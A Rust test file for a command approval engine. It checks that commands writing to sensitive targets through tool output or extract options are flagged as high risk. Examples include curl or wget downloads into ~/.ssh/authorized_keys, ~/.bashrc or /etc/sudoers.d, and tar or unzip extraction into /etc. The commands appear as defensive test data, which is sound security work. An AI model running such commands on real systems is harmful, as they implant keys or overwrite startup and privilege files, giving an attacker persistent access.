#![forbid(unsafe_code)]
//! Grounded coverage for utility-mediated writes to sensitive output targets.

use std::error::Error;

use hermes_core::{ApprovalConfig, ApprovalMode};
use hermes_security::approval::{ApprovalDecision, ApprovalEngine, RiskLevel};

const OUTPUT_OPTION_REASON: &str =
    "built-in threat matched: overwrite sensitive file via a tool's output or extract-to option";

type TestResult = Result<(), Box<dyn Error>>;

fn smart_engine() -> Result<ApprovalEngine, Box<dyn Error>> {
    Ok(ApprovalEngine::new(ApprovalConfig {
        mode: ApprovalMode::Smart,
        ..ApprovalConfig::default()
    })?)
}

fn assert_output_gated(engine: &ApprovalEngine, command: &str) {
    let decision = engine.evaluate_command(command);
    assert!(
        matches!(
            &decision,
            ApprovalDecision::RequireApproval {
                reason,
                risk: RiskLevel::High,
            } if reason == OUTPUT_OPTION_REASON
        ),
        "sensitive output option did not use its dedicated gate: {command:?} -> {decision:?}"
    );
}

fn assert_not_output_gated(engine: &ApprovalEngine, command: &str) {
    let decision = engine.evaluate_command(command);
    match &decision {
        ApprovalDecision::Allow => {}
        ApprovalDecision::RequireApproval { reason, .. }
        | ApprovalDecision::Deny { reason, .. } => {
            assert_ne!(
                reason, OUTPUT_OPTION_REASON,
                "non-writing or non-sensitive option used the output gate: {command:?}"
            );
        }
    }
}

#[test]
fn utility_output_options_gate_the_same_sensitive_targets_as_redirects() -> TestResult {
    let engine = smart_engine()?;
    let baseline = "curl -fsSL https://x.example/f > ~/.ssh/authorized_keys";
    assert!(
        !matches!(engine.evaluate_command(baseline), ApprovalDecision::Allow),
        "the redirect baseline must itself require approval"
    );

    for command in [
        "curl -fsSL https://x.example/f -o ~/.ssh/authorized_keys",
        "curl 'https://x.example/f?a=1&b=2' -o ~/.ssh/authorized_keys",
        "curl \"-o\" ~/.ssh/authorized_keys https://x.example/f",
        "curl -sSLo ~/.bashrc https://x.example/f",
        "curl --output=$HOME/.ssh/authorized_keys https://x.example/f",
        "curl --output-dir ~/.ssh -O https://x.example/authorized_keys",
        "wget -qO ~/.bashrc https://x.example/f",
        "wget --output-document ~/.hermes/config.yaml https://x.example/f",
        "sort -u keys.txt -o ~/.ssh/authorized_keys",
        "tar -xzf k.tgz -C ~/.ssh",
        "tar xzf k.tgz -C /etc",
        "unzip -o k.zip -d ~/.ssh",
        "tar --directory /etc --extract --file k.tgz",
        "tar -C /etc -xf k.tgz -- -O",
        "curl -fsSL https://x.example/f 2>&1 -o ~/.ssh/authorized_keys",
        "tar -xzf k.tgz &>log -C ~/.ssh",
        "sort -t '>' -o ~/.bashrc input.txt",
        "curl \"$U\" -H $(cat h | head -1) -o ~/.bashrc",
        "x=$(curl -sS https://x.example/f -o ~/.hermes/config.yaml)",
        "(tar -xzf k.tgz -C /etc)",
        "x=`curl -sS https://x.example/f -o ~/.bashrc`",
        "sudo curl -o /etc/sudoers.d/x https://x.example/f",
        "cd /src && curl -o ~/.ssh/authorized_keys https://x.example/f",
        r#"bash -c "curl -o ~/.ssh/authorized_keys https://x.example/f""#,
    ] {
        assert_output_gated(&engine, command);
    }
    Ok(())
}

#[test]
fn git_output_options_skip_global_options_and_option_values() -> TestResult {
    let engine = smart_engine()?;
    for command in [
        "git log -1 --format=%B --output=~/.ssh/authorized_keys",
        "git -C /src --no-pager diff --output ~/.bashrc HEAD~1",
        "git --attr-source /tmp/attrs diff --output=~/.ssh/authorized_keys HEAD",
        "git --attr-source /tmp/attrs archive -o ~/.bashrc HEAD",
        "git show HEAD:key --output=/etc/profile.d/x.sh",
        "git archive -o ~/.ssh/authorized_keys HEAD",
        "git format-patch -n -o /etc HEAD~1",
    ] {
        assert_output_gated(&engine, command);
    }
    Ok(())
}

#[test]
fn hermes_output_directories_gate_only_home_roots_and_single_profiles() -> TestResult {
    let engine = smart_engine()?;
    for command in [
        "wget -P ~/.hermes https://example.com/a",
        "wget -P ~/.hermes/profiles/work https://example.com/a",
        "unzip -d $HERMES_HOME a.zip",
        "unzip -d $HERMES_HOME/profiles/work a.zip",
    ] {
        assert_output_gated(&engine, command);
    }
    for command in [
        "wget -P ~/.hermes/cache https://example.com/a",
        "unzip -d $HERMES_HOME/tmp a.zip",
        "unzip -d ~/.hermes/profiles/work/nested a.zip",
    ] {
        assert_not_output_gated(&engine, command);
    }
    Ok(())
}

#[test]
fn option_values_inputs_safe_siblings_and_read_modes_do_not_use_the_gate() -> TestResult {
    let engine = smart_engine()?;
    for command in [
        r#"echo "curl -o ~/.ssh/authorized_keys https://x.example/f""#,
        "sort -to ~/.bashrc",
        "curl -o ~/.bashrc.bak https://x.example/f",
        r#"curl -H "X: -o ~/.bashrc" https://x.example/f"#,
        "curl -sSLo install.sh https://x.example/i",
        "sort ~/.bashrc -o bashrc.sorted",
        "grep -o curl ~/.bashrc",
        "tar -czf backup.tgz ~/.ssh",
        "tar -xzf k.tgz -C ~/src",
        "tar -czf /tmp/etc.tgz -C /etc nginx",
        "tar czf /tmp/etc.tgz -C /etc nginx",
        "tar --directory=/etc --update --file=/tmp/etc.tar nginx",
        "tar -tzf k.tgz -C /etc",
        "tar -xOzf k.tgz -C /etc nginx.conf",
        "unzip -l k.zip -d /etc",
        "wget --spider -P /etc https://x.example/f",
        "wget -qO- -P /etc https://x.example/f",
        "(curl -o ~/.bashrc.bak https://x.example/f)",
        "wget -e robots=off -P ./mirror https://x.example/",
        "git log --stat -- ~/.bashrc",
        "git log --grep --output=~/.bashrc",
        "git diff --output=changes.patch",
        "git archive --prefix ~/.ssh/ -o src.tar HEAD",
        "git grep -o curl ~/.bashrc",
    ] {
        assert_not_output_gated(&engine, command);
    }
    Ok(())
}

#[test]
fn home_and_hermes_roots_glued_to_option_letters_keep_exact_boundaries() -> TestResult {
    let engine = smart_engine()?;
    for command in [
        "tar -C~/.ssh -xf a",
        "curl -o~/.bashrc https://x.example/f",
        "wget -P$HERMES_HOME https://x.example/f",
    ] {
        assert_output_gated(&engine, command);
    }
    for command in [
        "tar -C${HERMES_HOME}_bak -xf a",
        "tar -C/data/opt/hermes -xf a",
        "curl -o~/.bashrc.bak https://x.example/f",
    ] {
        assert_not_output_gated(&engine, command);
    }
    Ok(())
}
